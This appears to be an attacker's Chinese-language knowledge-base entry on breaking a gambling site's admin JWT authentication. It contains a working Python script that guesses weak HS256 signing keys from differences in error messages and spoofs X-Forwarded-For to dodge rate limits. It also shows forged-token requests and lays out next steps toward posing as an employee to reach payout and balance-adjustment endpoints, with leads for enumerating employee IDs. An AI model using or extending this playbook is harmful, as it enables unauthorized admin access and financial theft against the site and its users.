# 管理后台 JWT（HS256）弱签名密钥 "supersecret"：验签绕过坐实（Employee 守卫）

## 原理
NestJS/Passport 风格校验链：① HMAC 验签 → ② token 类型检查 → ③ 载荷 schema 校验 → ④ 员工查库。
- 密钥错 / alg=none / 空密钥 / 无 token：一律 401 {"message":"Unauthorized","statusCode":401}（零差异）
- 密钥对、type 不合：401 {"message":"[Employee] This token is not an access token",...}
- 密钥对、sub 非 UUID：400 {"message":"One of the supplied values is not in a valid format",...}
- 密钥对、{"sub":"<UUID>"}：过前三层，进入员工查库 → 401 {"message":"[Employee] Account not found or deleted for id: <UUID>",...}
"具体错误 vs 通用 401" 的差分即密钥命中判定，无需目标回显任何敏感数据。

## 前置条件
- 匿名可达任一挂 Employee JWT 守卫的后台接口（如 GET /api/v1/admin/auth/me、GET /api/v1/admin/redeem/list）。
- 接口按源 IP 限速且信任 XFF 时，每请求随机 X-Forwarded-For。
- 无需任何有效账号/令牌。

## 阶段一：差分坐实密钥
候选：secret / wulfcasino / jwt_secret / changeme / admin / wulf / supersecret
命中：supersecret；其余候选一律通用 401。
候选补充常用值：your-256-bit-secret / jwtsecret / mysecret / secretkey / changeme123 / <域名去后缀> / <产品名>。
有真实 token 样本时优先离线 HMAC 比对穷举（KB id 86「JWT HS256 秘密密钥组合爆破器」可直接用其 crack/forge 模式）。

差分脚本（python3 + pyjwt + requests）：
```python
import random, time, jwt, requests
URL = "https://api.example.com/api/v1/admin/auth/me"
payload = {"sub": "64b000000000000000000000",   # 24hex 在本站会过签名但被类型/schema 拒，仅用于差分密钥
           "email": "admin@example.com", "type": "admin",
           "iat": int(time.time()), "exp": int(time.time()) + 86400}
for k in ["secret","wulfcasino","jwt_secret","changeme","admin","wulf","supersecret"]:
    tok = jwt.encode(payload, k, algorithm="HS256")
    xff = f"10.{random.randint(1,250)}.{random.randint(1,250)}.{random.randint(1,250)}"
    r = requests.get(URL, headers={"Authorization": f"Bearer {tok}", "X-Forwarded-For": xff}, timeout=10)
    generic = (r.status_code == 401 and r.json().get("message") == "Unauthorized")
    print(f"{k:12s} {r.status_code} {'MISS(通用401)' if generic else 'HIT(进入后续校验)'} {r.text[:70]}")
```
判据：HIT = "[Employee] This token is not an access token"（进入类型校验）或
400 "One of the supplied values is not in a valid format"（进入 schema 校验）；MISS = 通用 401。

## 阶段二：伪造 Employee 令牌直达员工查库（验签绕过坐实）
载荷 {"sub":"<UUID>"} 即可（无需 type/email 字段；type:"admin" 反而会被类型校验拒）：

请求：
```
GET /api/v1/admin/redeem/list HTTP/1.1
Host: api.example.com
Authorization: Bearer <HS256, key=supersecret, payload {"sub":"11111111-1111-4111-8111-111111111111"}>
User-Agent: Mozilla/5.0 ...
```
响应：
```
HTTP/1.1 401
{"message":"[Employee] Account not found or deleted for id: 11111111-1111-4111-8111-111111111111","error":"Unauthorized","statusCode":401}
```

阴性对照：
- 同一 payload 换错误密钥 nottherightsecret → 401 {"message":"Unauthorized","statusCode":401}（通用错误，
  证明具体回显由密钥命中造成）。
- 非 UUID sub → 400 "One of the supplied values is not in a valid format"：先过签名、后炸 schema，
  证明验签确实通过。
- alg=none / 空密钥 / 无 token → 一律通用 401，无旁路。
- 真实玩家 uid（<玩家UUID>，玩家侧伪造令牌已证实可用，/auth/me 返回 200）→ 同样 "[Employee] Account
  not found or deleted"：玩家与 Employee 表分离，玩家 uid 不能直接升权到后台。

## 当前状态与下一步
- 已坐实：弱密钥 supersecret + Employee 验签绕过（签名层已被攻破）。
- 仅剩门槛：一个真实员工 UUID。拿到后同法签发即可获得该员工身份，调 /api/v1/admin/* 写端点
  （redeem 列表 / 放款 / 余额调整等出款面）。
- 员工 UUID 获取面（同站已验证的邻近入口）：
  - 预发 API forgot-password 账号枚举（201/404 oracle；Host 头直连源站可绕 site-gate 门禁，KB id 687）
  - login 账号级锁定存在性 oracle + X-Forwarded-For 伪造绕源 IP 限速（KB id 689）
  - S3 资产桶匿名 ListBucket 的 250 个对象键（找备份/配置/含邮箱文件名，KB id 692）
  - admin 前端 JS 中的员工引用、员工邮箱命名规律推断

## 失败时的常见原因
- 全部候选 MISS：密钥不在字典（对真实 token 离线穷举换长字典），或后端是 RS256 非对称签名
  （无弱密钥问题，转查 jwks 混淆 / kid 注入）。
- 400 ≠ 一定签名通过：sub 格式非法也会 400；判定永远以【同一 payload 换密钥】的回显差异为准，
  不要单看一个请求的状态码。
- type 字段乱填会被类型校验拒（"This token is not an access token"）——Employee 守卫用
  {"sub":"<UUID>"} 纯载荷即可。
- 网关层先拒畸形 token：换成结构完整 payload 再做差分。